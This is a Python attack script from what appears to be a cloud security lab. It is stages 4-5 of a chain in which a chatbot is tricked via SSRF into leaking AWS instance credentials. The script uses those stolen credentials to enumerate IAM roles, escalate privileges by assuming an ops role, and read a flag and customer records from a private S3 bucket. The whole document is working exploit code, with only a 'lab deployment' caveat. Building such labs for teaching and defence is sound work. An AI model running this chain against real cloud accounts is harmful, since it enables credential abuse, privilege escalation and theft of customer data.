"""Stage 4-5 of the attack chain: use the stolen instance credentials from outside AWS.

Run ONLY against your own lab deployment.

    pip install boto3
    python attack/escalate.py --creds stolen.json --region us-east-1

stolen.json is the credentials JSON the chatbot leaked (AccessKeyId, SecretAccessKey, Token).
"""
from __future__ import annotations

import argparse
import json
import sys

try:
    import boto3
    from botocore.exceptions import ClientError
except ImportError:
    sys.exit("Install boto3 first: pip install boto3")


def step(n: int, text: str) -> None:
    print(f"\n[{n}] {text}")


def main() -> None:
    ap = argparse.ArgumentParser()
    ap.add_argument("--creds", required=True, help="JSON file with AccessKeyId, SecretAccessKey, Token")
    ap.add_argument("--region", default="us-east-1")
    ap.add_argument("--prefix", default="breachlab")
    ap.add_argument("--bucket", help="secrets bucket name, if listing buckets is not allowed")
    a = ap.parse_args()

    c = json.load(open(a.creds))
    s = boto3.Session(aws_access_key_id=c["AccessKeyId"], aws_secret_access_key=c["SecretAccessKey"],
                      aws_session_token=c["Token"], region_name=a.region)

    step(1, "Who am I? (sts get-caller-identity)")
    me = s.client("sts").get_caller_identity()
    print("   ", me["Arn"])
    account = me["Account"]

    step(2, "Recon: which roles exist? (iam list-roles)")
    try:
        roles = [r for r in s.client("iam").list_roles()["Roles"] if r["RoleName"].startswith(a.prefix)]
    except ClientError as e:
        sys.exit(f"    blocked: {e.response['Error']['Code']} - least privilege stopped recon")
    for r in roles:
        trust = json.dumps(r["AssumeRolePolicyDocument"])
        print(f"    {r['RoleName']:<24} trusts: {trust[:110]}")

    step(3, "Privilege escalation: assume the ops role that trusts our role (sts assume-role)")
    ops_arn = f"arn:aws:iam::{account}:role/{a.prefix}-ops-role"
    try:
        ops = s.client("sts").assume_role(RoleArn=ops_arn, RoleSessionName="helpbot-maintenance")["Credentials"]
    except ClientError as e:
        sys.exit(f"    blocked: {e.response['Error']['Code']} - the trust policy no longer allows this")
    o = boto3.Session(aws_access_key_id=ops["AccessKeyId"], aws_secret_access_key=ops["SecretAccessKey"],
                      aws_session_token=ops["SessionToken"], region_name=a.region)
    print("    now acting as", o.client("sts").get_caller_identity()["Arn"])

    step(4, "Find and read the private exports bucket (s3 ls / s3 cp)")
    s3 = o.client("s3")
    bucket = a.bucket or (next((b["Name"] for b in s3.list_buckets()["Buckets"] if b["Name"].startswith(f"{a.prefix}-secrets-")), None)
                          if _can_list(s3) else None)
    if not bucket:
        sys.exit("    could not list buckets; pass the bucket name from `terraform output secrets_bucket`")
    for key in ("exports/flag.txt", "exports/customer_records.csv"):
        body = s3.get_object(Bucket=bucket, Key=key)["Body"].read().decode()
        print(f"    s3://{bucket}/{key}:")
        print("     ", "\n      ".join(body.splitlines()[:4]))
    print("\nChain complete: chatbot prompt -> SSRF -> instance credentials -> role chaining -> private data.")


def _can_list(s3) -> bool:
    try:
        s3.list_buckets()
        return True
    except ClientError:
        return False


if __name__ == "__main__":
    main()
